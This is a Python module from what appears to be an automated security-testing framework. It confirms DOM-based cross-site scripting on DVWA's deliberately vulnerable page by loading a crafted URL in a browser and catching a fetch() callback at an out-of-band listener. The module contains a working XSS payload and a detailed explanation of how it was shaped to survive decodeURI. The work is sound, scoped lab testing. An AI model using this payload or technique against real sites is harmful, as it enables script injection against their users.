"""DOM-based XSS on DVWA's own XSS (DOM) page (standalone addition; not wired into the
planner's registry).

The one variant of the three that can never be detected by `HttpTool` alone, by design, not by
an engineering shortcut: DVWA's page source for this check (confirmed by hand before writing
this module) never sends the payload to the server at all --

    <script>
      if (document.location.href.indexOf("default=") >= 0) {
        var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
        document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
      }
      ...
    </script>

-- the vulnerable code is this inline client-side script, reading `document.location.href`
itself and writing it, unescaped, with `document.write`. An HTTP client sees only this static
script text, every time, no matter what `default=` value was requested; only a real browser
that actually executes it can show the injection happening. This matches
`docs/evidence/red/2026-12-24_unseen-target-dvwa.md`'s own finding that DVWA's DOM-XSS page has
no server-side piece at all to test -- this module is that follow-up, using the same
browser-plus-OOB-listener proof `xss_callback.py` and `xss_stored.py` already use.

Payload: the classic public DVWA DOM-XSS form (`English</option></select><script>...</script>`),
not percent-encoded -- and there is a real reason it must not be, found live while writing this
module. DVWA's own code reads `lang` TWICE: raw (in the `<option value='...'>` attribute, never
decoded) and through `decodeURI(lang)` (the visible text). `decodeURI` -- unlike
`decodeURIComponent` -- deliberately leaves `: / ? & = + $ , ; @ #` percent-encoded even when
asked to decode, precisely so a decoded URI stays a valid URI; a first version of this payload
used `quote()` on the whole thing and a `new Image().src='...'` beacon, and failed live because
`=` survived as `%3D` inside the decoded text, breaking the attribute syntax. `<` and `>` are
NOT in that reserved set, so `decodeURI` restores them from Chromium's own `%3C`/`%3E` url-bar
encoding -- which is also why the raw payload can close the tags with real `<`/`>` without ever
being quoted at all. The beacon itself uses `fetch(...)`, not an assignment, so it needs no `=`
sign and survives `decodeURI` untouched. No login is needed for this specific page (DVWA's
documented default already allows viewing it once logged in, same session every other DVWA
module here already needs; `run()` still authenticates first for consistency with the other
modules, not because this page's own sink requires it).
"""

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.domains.web import dvwa_auth
from red.lab import OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

DVWA_INTERNAL = "http://172.30.0.60"
XSS_D_PATH = "/vulnerabilities/xss_d/"
RENDER_WAIT_MS = 1500


def _beacon_js(listener: str, token: str) -> str:
    """No `=` sign (a plain call, not an assignment) -- see the module docstring for why that
    matters: `decodeURI` would leave a literal `=` percent-encoded, breaking the payload."""
    return f"fetch('{listener.rstrip('/')}/xss/{token}')"


def build_dom_url(base_url: str, listener: str, token: str, *, path: str = XSS_D_PATH) -> tuple[str, str]:
    """Closes the `<select>` `document.write` is building, then a real `<script>` tag --
    `document.write`-injected markup runs, unlike setting `innerHTML` after the fact would need
    to be handled differently; this sink is specifically `document.write`, confirmed above. Not
    percent-encoded: see the module docstring for why that must not happen here."""
    payload = f"English</option></select><script>{_beacon_js(listener, token)}</script>"
    return f"{base_url.rstrip('/')}{path}?default={payload}", payload


def _cookies_for_browser(http: HttpTool, base_url: str) -> list[dict]:
    return [
        {"name": name, "value": value, "url": base_url}
        for name, value in http._client.cookies.items()  # noqa: SLF001 - no public API needed beyond this
    ]


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="DOM-based XSS: a client-side script writes location.href unescaped",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = DVWA_INTERNAL, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
) -> VerifiedFinding | None:
    """Log in (for session consistency with the other DVWA modules), visit the crafted URL in a
    real browser, then check the listener. INCONCLUSIVE, not a guess, if login fails."""
    token = token or new_token()
    dom_url, payload = build_dom_url(base_url, listener, token)
    candidate = _candidate(dom_url)

    with HttpTool(run_id, guard=guard, flows=flows) as http:
        if not dvwa_auth.login_and_set_security_low(http, base_url):
            proof = Proof("oob_callback", "a working DVWA login", "login or security-level change failed")
            return keep(candidate, Verdict.INCONCLUSIVE, proof)
        cookies = _cookies_for_browser(http, base_url)

    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        if cookies:
            await browser._context.add_cookies(cookies)  # noqa: SLF001 - no public API needed beyond this
        await browser.visit(dom_url, wait_ms=RENDER_WAIT_MS)

    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[{"method": "GET", "path": XSS_D_PATH, "note": f"default={payload}"}],
        ).judge()
    return keep(candidate, verdict, proof)
